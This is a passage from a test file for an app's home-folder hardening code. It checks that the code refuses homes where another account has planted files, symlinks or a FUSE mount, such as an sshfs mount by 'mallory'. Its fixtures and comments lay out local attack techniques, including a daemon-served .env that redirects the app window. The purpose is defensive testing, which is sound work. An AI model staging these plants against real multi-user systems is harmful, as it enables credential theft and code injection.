   * and the special-entry chmod then reach each entry by its path, with the
   * same identity checks. */
  it.runIf(process.platform === 'darwin')('works on a macOS volume that resolves no file IDs', async () => {
    control.volumeIdsResolve = false;
    const notes = write(path.join(home, 'projects', 'p', 'notes.md'), 0o644);
    const writeOnly = write(path.join(home, 'drop-box'), 0o244);
    const root = folder(path.join(home, 'accounts', 'b'), 0o755);

    pinAccountRoots(home, LINUX);
    createPrivateAccountRoot(home, 'c');
    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened', skipped: 0 });
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });

    expect(modeOf(notes)).toBe(0o600);
    expect(modeOf(path.join(home, 'projects', 'p'))).toBe(0o700);
    expect(modeOf(writeOnly)).toBe(0o200);
    expect(modeOf(root)).toBe(0o700);
    expect(modeOf(path.join(home, 'accounts', 'c'))).toBe(0o700);
  });

  it('skips, without entering, what another account owns', async () => {
    const db = write(path.join(home, 'cowork.db'), 0o644);
    const uid = fs.statSync(db).uid;
    // Every entry now reads as another account's, the home included.
    vi.spyOn(process, 'getuid').mockReturnValue(uid + 1);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'skipped', reason: 'another-owner' });
    expect(modeOf(db)).toBe(0o644);
  });

  it('refuses the home, naming a folder and a file inside it that another account owns, leaves both where they are without entering or changing them, and says which in one event', async () => {
    const theirFolder = folder(path.join(home, 'projects', 'theirs'), 0o755);
    const belowTheirs = write(path.join(theirFolder, 'notes.md'), 0o644, 'their notes');
    const theirFile = write(path.join(home, 'projects', 'their.db'), 0o644, 'their rows');
    const mine = write(path.join(home, 'projects', 'mine.db'), 0o644, 'my rows');
    control.ownedByAnotherAccount = new Set([theirFolder, theirFile]);

    const result = await tightenHomeOnce(home, LINUX);

    expect(result).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { count: 2 } });
    expect(result.kind === 'refused' && [...(result.named?.entries ?? [])].sort()).toEqual([theirFile, theirFolder]);
    expect([modeOf(theirFolder), modeOf(theirFile), fs.readFileSync(belowTheirs, 'utf8'), fs.readFileSync(theirFile, 'utf8')]).toEqual([0o755, 0o644, 'their notes', 'their rows']);
    expect(control.lstatCalls).not.toContain(belowTheirs);
    expect([modeOf(mine), fs.readFileSync(mine, 'utf8')]).toEqual([0o600, 'my rows']);
    const events = warnings(FOREIGN_EVENT);
    expect(events).toHaveLength(1);
    expect(events[0][4]).toEqual({ count: 2, entries: expect.arrayContaining([path.join('projects', 'their.db'), path.join('projects', 'theirs')]) });
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    expect(fs.existsSync(path.join(home, MOVED_ASIDE_DIR))).toBe(false);
  });

  /* An older build could leave the home writable by another account, which
   * could plant a link at a name Cowork writes, to have the user's write land
   * in a file of the user's that the link names. */
  it('refuses the home for a link another account owns, naming it, never following it, and leaves the link and the file it names as they are', async () => {
    const target = write(path.join(root, 'notes-a.txt'), 0o644, 'KEEP-A');
    const link = path.join(folder(home, 0o755), '.server-clears-pending-credentials');
    fs.symlinkSync(target, link);
    control.linkOfAnotherAccount = new Set([link]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([link]));

    expect([fs.lstatSync(link).isSymbolicLink(), fs.readlinkSync(link)]).toEqual([true, target]);
    expect([fs.readFileSync(target, 'utf8'), modeOf(target)]).toEqual(['KEEP-A', 0o644]);
  });

  /* A bind mount on the home's own device shows the home's st_dev, so only
   * /proc/self/mountinfo tells it apart, and only the user or an
   * administrator can mount there. */
  it('leaves a bind mount of another account’s folder on the home’s own device as it is, by its mount table entry, and records the marker', async () => {
    const bound = folder(path.join(home, 'bound'), 0o755);
    const below = write(path.join(bound, 'notes.md'), 0o644);
    control.ownedByAnotherAccount = new Set([bound]);
    control.mountInfo = `2 1 8:1 / ${bound} rw - ext4 /dev/test rw`;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect([fs.readFileSync(below, 'utf8'), modeOf(bound)]).toEqual(['x', 0o755]);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  it('leaves an entry another account owns on another device, a mount top, as it is, and records the marker', async () => {
    const mount = folder(path.join(home, 'mounted'), 0o755);
    const below = write(path.join(mount, 'notes.md'), 0o644);
    control.ownedByAnotherAccount = new Set([mount]);
    control.onAnotherDevice = new Set([mount]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

    expect([fs.existsSync(mount), modeOf(mount), modeOf(below)]).toEqual([true, 0o755, 0o644]);
    expect(fs.existsSync(path.join(home, MOVED_ASIDE_DIR))).toBe(false);
    expect(control.lstatCalls).not.toContain(below);
  });

  /* Linux won't let the user empty a folder another account owns, so the
   * refusal names it and says what to do: delete it, or make it the user's.
   * A link made the user's is one the pass takes without following it, and
   * it still leads where another account decides, so a link must go. */
  it('names up to five of the entries another account owns, with their count, and what to do', async () => {
    const theirs = Array.from({ length: NAMED_ENTRIES_CAP + 2 }, (_, index) => write(path.join(home, `planted-${index}.txt`), 0o644));
    control.ownedByAnotherAccount = new Set(theirs);

    const result = await tightenHomeOnce(home, LINUX);

    expect(result).toMatchObject({ kind: 'refused', refusal: 'another-owner-in-home', named: { count: 7 } });
    const named = result.kind === 'refused' ? result.named! : { entries: [], count: 0 };
    expect(named.entries).toHaveLength(NAMED_ENTRIES_CAP);
    expect(theirs).toEqual(expect.arrayContaining([...named.entries]));
    expect(new PrivateFolderError('another-owner-in-home', named.entries[0], { named }).message).toBe(
      `Another account owns ${named.entries.join(', ')} and 2 more in your Cowork folder, or can change them or what they lead to. Have an administrator check them and replace any unsafe entry with a private copy, then start Cowork again. Remove unsafe links without following them`,
    );
    expect(new PrivateFolderError('another-owner-in-home', theirs[0]).message).toBe(
      `Another account owns ${theirs[0]} in your Cowork folder, or can change it or what it leads to. Have an administrator check it and replace any unsafe entry with a private copy, then start Cowork again. Remove unsafe links without following them`,
    );
    expect(new PrivateFolderError('another-owner-in-home', theirs[0], { named: { entries: theirs.slice(0, 3), count: 3 } }).message).toContain(`${theirs[0]}, ${theirs[1]} and ${theirs[2]} in your Cowork folder, or can change them or what they lead to. Have an administrator check them`);
    expect(theirs.every((entry) => fs.existsSync(entry))).toBe(true);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
    expect(warnings(FOREIGN_EVENT)).toHaveLength(1);
  });

  it.each([
    ['a file of the user’s', () => write(path.join(home, MOVED_ASIDE_DIR), 0o644)],
    ['a link of the user’s to a folder of the user’s', () => fs.symlinkSync(folder(path.join(root, 'elsewhere'), 0o755), path.join(home, MOVED_ASIDE_DIR))],
  ])('passes over a .moved-aside that is %s, changing nothing there, and records the marker', async (_case, plant) => {
    plant();
    const before = fs.lstatSync(path.join(home, MOVED_ASIDE_DIR)).mode;

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(fs.lstatSync(path.join(home, MOVED_ASIDE_DIR)).mode).toBe(before);
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(true);
  });

  it('refuses a home whose .moved-aside is another account’s folder, naming it, as any entry of that account’s', async () => {
    const aside = folder(path.join(home, MOVED_ASIDE_DIR), 0o777);
    control.ownedByAnotherAccount = new Set([aside]);
    write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([aside]));
    expect(fs.existsSync(path.join(home, PRIVATE_MODES_MARKER))).toBe(false);
  });

  /* Base checks a cached bundle before each load, but the window reads it
   * after that check, and another account could hold a bundle file open for
   * writing from when an older build left the cache group-writable. */
  it('removes the OTA UI cache in whichever home it passes first, so another channel’s build passing a home removes that home’s cache too, and keeps a cache made later', async () => {
    const bundle = write(path.join(home, 'ui-cache', 'current', 'index.html'), 0o664, '<html>old</html>');

    expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    expect(fs.existsSync(path.join(home, 'ui-cache'))).toBe(false);

    write(bundle, 0o600, '<html>new</html>');
    expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'already-tightened' });
    expect(fs.readFileSync(bundle, 'utf8')).toBe('<html>new</html>');
  });

  /* A file another account dropped anywhere in the home must not keep a
   * cache it may still hold a bundle file of open for writing. */
  it('removes the OTA UI cache in a home it refuses for another account’s entry elsewhere', async () => {
    write(path.join(home, 'ui-cache', 'current', 'index.html'), 0o664, '<html>old</html>');
    const planted = write(path.join(home, 'projects', 'planted'), 0o644);
    control.ownedByAnotherAccount = new Set([planted]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));

    expect(fs.existsSync(path.join(home, 'ui-cache'))).toBe(false);
    expect(fs.existsSync(planted)).toBe(true);
  });

  /* The pass never removes what another account owns, so a cache that holds
   * such an entry stays, and the window serves its bundled renderer while the
   * home is refused (`checkServableSlot` in ui-updater.ts). */
  it.each([
    ['holds another account’s file', (cache: string) => write(path.join(cache, 'current', 'assets', 'index.js'), 0o644)],
    ['is another account’s folder', (cache: string) => cache],
  ])('keeps an OTA UI cache that %s where it is, and refuses the home for it', async (_case, theirs) => {
    const cache = folder(path.join(home, 'ui-cache'), 0o755);
    const bundle = write(path.join(cache, 'current', 'index.html'), 0o644, '<html>old</html>');
    const planted = theirs(cache);
    control.ownedByAnotherAccount = new Set([planted]);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));

    expect(fs.existsSync(planted)).toBe(true);
    expect(fs.readFileSync(bundle, 'utf8')).toBe('<html>old</html>');
    expect(startRefusalOfHome(home)).toMatchObject({ refusal: 'another-owner-in-home', entry: planted });
  });

  /* server-process registers the hook, and stops a sidecar that started
   * before the pass found the entry. */
  it('tells the hook server-process registers as soon as it records another account’s entry, so a sidecar already running on the home stops', async () => {
    const planted = write(path.join(home, 'projects', 'p', 'notes.md'), 0o644);
    control.ownedByAnotherAccount = new Set([planted]);
    const refusedThen: (PrivateFolderError | null)[] = [];
    setHomeRefusedHook(() => refusedThen.push(startRefusalOfHome(home)));
    try {
      expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));
    } finally {
      setHomeRefusedHook(null);
    }

    expect(refusedThen).toHaveLength(1);
    expect(refusedThen[0]).toMatchObject({ refusal: 'another-owner-in-home', entry: planted });
  });

  /* fusermount lets any account that can write a folder mount its own
   * filesystem there, as an older build's group-writable folders let one,
   * and its daemon answers each lookup there as it likes: with any owner and
   * mode, with an error, or never. So the pass names such a mount's top from
   * the mount table, and never looks at it. */
  describe('a FUSE mount another account made in the home', () => {
    const fuseLine = (mountPoint: string, uid: number) => `36 25 0:50 / ${mountPoint} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${uid},group_id=${uid},allow_other\n`;
    const theirs = () => process.getuid!() + 1;
    const marker = () => path.join(home, PRIVATE_MODES_MARKER);

    it('refuses the home for its top anywhere in it, naming it, and leaves one the user made', async () => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      control.mountInfo = fuseLine(streams, theirs());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([streams]));
      expect(fs.existsSync(marker())).toBe(false);

      control.mountInfo = fuseLine(streams, process.getuid!());
      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    });

    /* A mount made after the pass read the table sits on another device, as
     * any mount does, and the pass leaves any other one as it is. */
    it('refuses the home for its top when it is made after the pass read the table, by the table read again when the pass finds it', async () => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      control.onAnotherDevice.add(streams);
      control.mountInfo = () => (control.lstatCalls.includes(streams) ? fuseLine(streams, theirs()) : '');

      expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([streams]));
      expect(fs.existsSync(marker())).toBe(false);
    });

    /* The pass judges a mount made after its first read of the table by the
     * table read again at the name it reached, compared exactly. So where
     * that account mounted through another spelling of the name, as `STREAMS`
     * on a filesystem that folds case, the pass passes the mount over and
     * records its marker, as the README's limit says, and the start's own
     * read of the table refuses the home. Where the first read lists that
     * mount, the pass names it from the table before its walk. */
    it.each([
      ['after the pass’s first read', 'passes it over and records its marker', true],
      ['before the pass’s first read', 'names its top and refuses the home', false],
    ])('for a mount at a case variant of a name in the home made %s of the table, the pass %s, and the start’s own check refuses the home', async (_case, _verdict, late) => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      const variant = path.join(home, 'accounts', 'a', 'STREAMS');
      control.onAnotherDevice.add(streams);
      control.mountInfo = late ? () => (control.lstatCalls.includes(streams) ? fuseLine(variant, theirs()) : '') : fuseLine(variant, theirs());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(late ? { kind: 'tightened', changed: 2, skipped: 0 } : mountsRefusedFor([variant]));
      expect(fs.existsSync(marker())).toBe(late);
      expect(startRefusalOfHome(home, LINUX)).toMatchObject({ refusal: 'another-owner-in-home', entry: variant });
    });

    /* A btrfs subvolume sits on another device without being a mount, so the
     * table lists nothing there. */
    it.each([
      ['as the user’s own FUSE mount', (streams: string) => fuseLine(streams, process.getuid!())],
      ['as no mount at all, as a btrfs subvolume', () => ''],
    ])('leaves an entry on another device that the table, read again, names %s', async (_case, readAgain) => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      control.onAnotherDevice.add(streams);
      control.mountInfo = () => (control.lstatCalls.includes(streams) ? readAgain(streams) : '');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
    });

    it.each([
      ['fails it with EIO', 'EIO'],
      ['denies it', 'EACCES'],
    ])('refuses the home for its top without the lstat its daemon %s, and records the refusal for the start', async (_case, code) => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      control.mountInfo = fuseLine(streams, theirs());
      control.lstatFails = new Map([[streams, code]]);
      // What the pass had looked at below the home's top when it first recorded the refusal.
      const lookedAt: string[][] = [];
      setHomeRefusedHook(() => lookedAt.push(control.lstatCalls.filter((entry) => entry.startsWith(path.join(home, 'accounts')))));
      try {
        expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([streams]));
      } finally {
        setHomeRefusedHook(null);
      }

      expect(control.lstatCalls).not.toContain(streams);
      expect(lookedAt[0]).toEqual([]);
      expect(startRefusalOfHome(home)).toMatchObject({ refusal: 'another-owner-in-home', entry: streams });
      expect(fs.existsSync(marker())).toBe(false);
    });

    it('refuses the home for its top at a name that starts as uv’s does before the walk, and judges uv by its own entries', async () => {
      const old = folder(path.join(home, 'uv-old'), 0o700);
      const notes = write(path.join(home, 'notes.md'), 0o600);
      const tools = folder(path.join(home, 'uv', 'tools'), 0o700);
      control.mountInfo = fuseLine(old, theirs());
      const lookedAt: string[][] = [];
      setHomeRefusedHook(() => lookedAt.push([...control.lstatCalls]));
      try {
        expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([old]));
      } finally {
        setHomeRefusedHook(null);
      }

      expect(lookedAt[0]).not.toContain(notes);
      expect(fs.existsSync(tools)).toBe(true);
    });

    it('refuses the home for its top below .claude-mindshub/tasks, which the pass never enters', async () => {
      const mounted = folder(path.join(home, 'accounts', 'a', 'projects', 'p', '.claude-mindshub', 'tasks', 't1', 'src'), 0o700);
      control.mountInfo = fuseLine(mounted, theirs());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([mounted]));
      expect(fs.existsSync(marker())).toBe(false);
    });

    it.each([
      ['at the user’s .moved-aside, which it names', () => path.join(home, MOVED_ASIDE_DIR), true],
      ['below the user’s .moved-aside, which nothing reads', () => path.join(home, MOVED_ASIDE_DIR, '20261101T000000.000Z'), false],
      ['below a uv the user’s pass moved out of the way, which nothing reads', () => path.join(home, '.cowork-discarded-uv-20261101T000000.000Z', 'tools'), false],
    ])('takes its top %s', async (_case, top, named) => {
      const mounted = folder(top(), 0o700);
      fs.chmodSync(path.join(home, path.relative(home, mounted).split(path.sep)[0]), 0o700);
      control.mountInfo = fuseLine(mounted, theirs());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(named ? mountsRefusedFor([mounted]) : { kind: 'tightened', changed: 0, skipped: 0 });
    });

    /* The table's last line at a mount point is not always the mount on
     * top, as after root's `mount --move` of an older mount there, so every
     * line counts, and another account's refuses whichever comes last. */
    it.each([
      ['another account’s on top of the user’s', () => [process.getuid!(), theirs()]],
      ['the user’s on top of another account’s', () => [theirs(), process.getuid!()]],
    ])('refuses a mount point the table lists twice, once as another account’s FUSE mount: %s', async (_case, owners) => {
      const streams = folder(path.join(home, 'accounts', 'a', 'streams'), 0o700);
      control.mountInfo = owners().map((uid) => fuseLine(streams, uid)).join('');

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject(mountsRefusedFor([streams]));
      expect(fs.existsSync(marker())).toBe(false);
    });

    /* Everything Cowork reads or writes there goes to that account's daemon,
     * which serves a marker as readily as anything else. */
    it('refuses a home that is itself its top, whatever marker the daemon serves, with every later pin of it and the start', async () => {
      write(path.join(home, 'accounts', 'a', '.env'), 0o600);
      fs.writeFileSync(marker(), MARKER_BODY, { mode: 0o600 });
      control.mountInfo = fuseLine(home, theirs());

      expect(await homePassIsDone(home, LINUX)).toBe(false);
      expect(await tightenHomeOnce(home, LINUX)).toEqual(homeOnMountRefused(home));

      expect(refusalOfHome(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
    });

    /* A home not made yet beside such a top, in a folder that lists the top's
     * own name, is refused by that top before any lookup, and the pass's
     * refusal keeps the home's path, since making it lets the check go on,
     * as the pin's refusal keeps it. */
    it('keeps the home to make in its refusal of a home not made yet beside the top in a folder that lists the top’s own name', async () => {
      const shared = folder(path.join(root, 'shared'), 0o755);
      const top = folder(path.join(shared, 'theirs'), 0o700);
      const unmade = path.join(shared, 'cowork');
      control.mountInfo = fuseLine(top, theirs());

      expect(await tightenHomeOnce(unmade, LINUX)).toEqual({ ...homeOnMountRefused(top), missing: unmade });
      expect(refusalOfHome(unmade, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: top, missing: unmade });
    });

    /* sshfs reports its own account as each entry's owner unless `-o uid=`
     * says otherwise, so the pin and the pass take such a home for another
     * account's, and only the mount table shows whose daemon serves `uv`. */
    it('refuses the start from a home that is itself its top when its daemon reports that account as the home’s owner', async () => {
      control.mountInfo = fuseLine(home, theirs());
      control.ownedByAnotherAccount = new Set([home]);

      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
      expect(await homePassIsDone(home, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      expect(await tightenHomeOnce(home, LINUX)).toEqual(homeOnMountRefused(home));
      expect(refusalOfHome(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
    });

    /* That account's daemon can fail Cowork's lookups and still serve the
     * sidecar, which a FUSE daemon tells apart by the process that asks. */
    const failsLookupsOf = (...entries: string[]) => {
      const realpath = fs.promises.realpath;
      vi.spyOn(fs.promises, 'realpath').mockImplementation((async (...args: Parameters<typeof fs.promises.realpath>) => {
        if (entries.includes(String(args[0]))) throw Object.assign(new Error(`EIO: i/o error, realpath '${String(args[0])}'`), { code: 'EIO' });
        return realpath(...args);
      }) as typeof fs.promises.realpath);
      control.openDenied = new Set(entries);
      control.openDeniedCode = 'EIO';
      control.lstatFails = new Map(entries.map((entry) => [entry, 'EIO']));
    };

    it('refuses the start, the pass and every later pin of a home that is itself its top when its daemon fails every lookup of the home', async () => {
      control.mountInfo = fuseLine(home, theirs());
      failsLookupsOf(home);

      expect(await homePassIsDone(home, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      expect(await tightenHomeOnce(home, LINUX)).toEqual(homeOnMountRefused(home));
      expect(refusalOfHome(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
    });

    /* Boot pins the home, and the legacy migration then writes into it,
     * before any pass has run. */
    it('refuses every pin of a home that is itself its top before any lookup of it, with no pass, so the migration writes no legacy .env there', async () => {
      const legacy = folder(path.join(root, '.anton'), 0o700);
      fs.writeFileSync(path.join(legacy, '.env'), 'ANTON_API_KEY=secret\n', { mode: 0o600 });
      control.mountInfo = fuseLine(home, theirs());
      failsLookupsOf(home);
      control.syncLookupsFail = new Set([home]);

      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
      expect(refusalOfHome(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      await expect(migrateLegacyHomeInto('prod', home, legacy, LINUX)).rejects.toThrow(`Another account's FUSE mount at ${home}`);
      // No mkdirSync, lstatSync, realpathSync or other synchronous lookup of the home came first.
      expect(control.syncLookups).toEqual([]);
      control.syncLookupsFail = new Set();
      expect(fs.existsSync(path.join(home, '.env'))).toBe(false);
    });

    /* A daemon can also hold a lookup for good, as one that never answers an
     * open or a listing of its own root, which no pin makes. */
    const stallsLookupsOf = (...entries: string[]) => {
      const never = <T>() => new Promise<T>(() => undefined);
      const { realpath, open, readdir } = fs.promises;
      vi.spyOn(fs.promises, 'realpath').mockImplementation(((...args: Parameters<typeof fs.promises.realpath>) => (entries.includes(String(args[0])) ? never() : realpath(...args))) as typeof fs.promises.realpath);
      vi.spyOn(fs.promises, 'open').mockImplementation(((...args: Parameters<typeof fs.promises.open>) => (entries.includes(String(args[0])) ? never() : open(...args))) as typeof fs.promises.open);
      vi.spyOn(fs.promises, 'readdir').mockImplementation(((...args: Parameters<typeof fs.promises.readdir>) => (entries.includes(String(args[0])) ? never() : readdir(...args))) as typeof fs.promises.readdir);
    };

    it('refuses the pass and every later pin of a home that is itself its top before any lookup of the home, when its daemon never answers one', async () => {
      control.mountInfo = fuseLine(home, theirs());
      stallsLookupsOf(home);

      expect(await tightenHomeOnce(home, LINUX)).toEqual(homeOnMountRefused(home));
      expect(refusalOfHome(home, LINUX)).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
    });

    it('refuses the start from a home that is a link to its top, reading the link but never the top', async () => {
      const mounted = folder(path.join(root, 'shared', 'cowork'), 0o700);
      const linked = path.join(root, 'linked-home');
      fs.symlinkSync(path.join('shared', 'cowork'), linked);
      control.mountInfo = fuseLine(mounted, theirs());
      failsLookupsOf(linked, mounted);

      expect(await homePassIsDone(linked, LINUX)).toBe(false);
      expect(await toolEnvironmentRefusal(linked, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted });
    });

    /* The kernel takes a `..` after a link from where that link leads,
     * which folding the link's text would not. */
    it('refuses every pin and the start of a home that is a link through a `..` after a link to its top', async () => {
      const mounted = folder(path.join(root, 'srv', 'shared', 'cowork'), 0o700);
      fs.symlinkSync(folder(path.join(root, 'srv', 'x'), 0o700), path.join(root, 'a'));
      const linked = path.join(root, 'linked-home');
      fs.symlinkSync(['a', '..', 'shared', 'cowork'].join(path.sep), linked);
      control.mountInfo = fuseLine(mounted, theirs());
      failsLookupsOf(mounted);

      expect(() => pinPrivateDir(linked, LINUX)).toThrow(`Another account's FUSE mount at ${mounted}`);
      expect(await toolEnvironmentRefusal(linked, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted });
    });

    /* The pass looks nothing up in the home until the table says whose
     * program answers there, the removal of a `uv` it moved aside included,
     * so a read of the table that fails ends the pass, which runs again at
     * the next launch, and the next check that reads the table refuses the
     * home. Before, the pass went on to that removal, and to the look for its
     * marker, and refused the home only at its own later read of the table. */
    it('ends the pass with no lookup of a home that is itself its top where the pass’s read of the table fails, and the next pin, which reads it, refuses the home', async () => {
      control.mountInfo = fuseLine(home, theirs());
      control.mountInfoFailures = ['EMFILE'];
      const discarded = folder(path.join(home, '.cowork-discarded-uv-20261101T000000.000Z', 'tools'), 0o700);
      const lookups = vi.spyOn(fs.promises, 'realpath');

      expect(await tightenHomeOnce(home, LINUX)).toEqual({ kind: 'incomplete', changed: 0, failures: 1, failure: { kind: 'entry', entry: home, code: 'EMFILE' } });
      expect(lookups).not.toHaveBeenCalled();
      expect([control.mountInfoReads, fs.existsSync(discarded)]).toEqual([1, true]);
      expect(warnings('private_files_could_not_tighten_every_entry_in_a_home')).toHaveLength(1);
      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
    });

    it('refuses a home the table lists twice, once as another account’s FUSE mount, whichever line comes last', async () => {
      control.mountInfo = fuseLine(home, theirs()) + fuseLine(home, process.getuid!());

      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: home });

      control.mountInfo = fuseLine(home, process.getuid!()) + fuseLine(home, theirs());
      expect(await toolEnvironmentRefusal(home, { ...LINUX, limitMs: 5_000 })).toMatchObject({ refusal: 'others-fuse-mount', entry: home });
    });

    /* An administrator can already act as root; a `user_id` that is no
     * number names no account Cowork can tell apart. */
    it.each([
      ['an administrator’s, as root’s', () => process.getuid!() + 2, false],
      ['one whose user_id is no number, as another account’s', () => 'abc', true],
    ])('judges a home that is itself the top of a FUSE mount by its maker at every pin: %s', (_case, maker, refused) => {
      linuxAccounts({ admins: [{ name: 'ops', uid: process.getuid!() + 2 }] });
      control.mountInfo = `36 25 0:50 / ${home} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs ops@host:/ rw,user_id=${maker()},group_id=27,allow_other\n`;

      if (refused) expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
      else expect(() => pinPrivateDir(home, LINUX)).not.toThrow();
      expect(refusalOfHome(home, LINUX) !== null).toBe(refused);
    });

    it('passes a home that is the top of the user’s own FUSE mount', async () => {
      control.mountInfo = fuseLine(home, process.getuid!());
      folder(home, 0o700);

      expect(await tightenHomeOnce(home, LINUX)).toMatchObject({ kind: 'tightened' });
      expect(await homePassIsDone(home, LINUX)).toBe(true);
      expect(refusalOfHome(home, LINUX)).toBeNull();
    });

    /* Runs `body` while process.platform reads linux, for the readers and
     * writers whose callers take the platform from the process, as
     * readEnvFileAt, writePrivateFileSync and writeEnvFileAtomic do. */
    const asLinuxProcess = async <T>(body: () => T | Promise<T>): Promise<T> => {
      const before = Object.getOwnPropertyDescriptor(process, 'platform')!;
      Object.defineProperty(process, 'platform', { value: 'linux' });
      try {
        return await body();
      } finally {
        Object.defineProperty(process, 'platform', before);
      }
    };
    const SKIPPED = 'private_files_skipped_a_file_another_account_owns_in_a_home';

    /* The main process reads the home's `.env` for each window it opens
     * (`getDevMode` in app.ts), and that account's daemon would serve a
     * `DEV_MODE=live` there, under the user's own owner, that loads the
     * window from a local port. */
    it('reads no file in a home that is itself its top, whatever owner its daemon reports, before any lookup of the file', async () => {
      const env = write(path.join(home, '.env'), 0o600, 'DEV_MODE=live\n');
      control.mountInfo = fuseLine(home, theirs());

      expect(() => pinPrivateDir(home, LINUX)).toThrow(`Another account's FUSE mount at ${home}`);
      expect(await asLinuxProcess(() => readEnvFileAt(env))).toEqual({});
      control.syncLookupsFail = new Set([env]);
      expect(readOwnTextFileSync(env, LINUX)).toBeNull();
      expect(control.syncLookups).toEqual([]);
      expect(warnings(SKIPPED)).toHaveLength(2);
    });

    /* The pass refuses only the start for an entry another account owns in
     * the home, and every pin of the home goes on, so the reads and writes of
     * the account's files below that mount must stop by themselves. */
    it('reads and writes no file below its top at an account root, where the pass refuses only the start', async () => {
      linuxAccounts({});
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      const env = write(path.join(account, '.env'), 0o600, 'DEV_MODE=live\n');
      control.mountInfo = fuseLine(account, theirs());

      expect(await tightenHomeOnce(home, LINUX)).toEqual(mountsRefusedFor([account]));
      expect(startRefusalOfHome(home, LINUX)).toMatchObject({ refusal: 'another-owner-in-home' });
      expect(() => pinPrivateDir(home, LINUX)).not.toThrow();
      expect(await asLinuxProcess(() => readEnvFileAt(env))).toEqual({});
      await expect(asLinuxProcess(() => writePrivateFileSync(path.join(account, 'state.json'), '{}'))).rejects.toThrow(`Another account's FUSE mount at ${account}`);
      await expect(asLinuxProcess(() => writeEnvFileAtomic(env, 'ANTON_API_KEY=secret\n'))).rejects.toThrow(`Another account's FUSE mount at ${account}`);
      await expect(asLinuxProcess(() => updateEnvFile(env, (content) => `${content ?? ''}ANTON_API_KEY=secret\n`))).rejects.toThrow(`Another account's FUSE mount at ${account}`);
      expect(fs.readFileSync(env, 'utf8')).toBe('DEV_MODE=live\n');
      expect(fs.readdirSync(account)).toEqual(['.env']);
    });

    /* The account records and the browser store write their own temp file
     * and rename or link it into place, and pin nothing first. */
    it('writes no account record and no browser store in a home that is itself its top, and looks nothing up there', async () => {
      const account = folder(path.join(home, 'accounts', 'a'), 0o700);
      control.mountInfo = fuseLine(home, theirs());
      control.syncLookupsFail = new Set([home]);

      await asLinuxProcess(() => {
        expect(() => writeActiveAccountSync(home, 'acct-1')).toThrow(`Another account's FUSE mount at ${home}`);
        expect(() => markActiveAccountUnresolved(home)).toThrow(`Another account's FUSE mount at ${home}`);
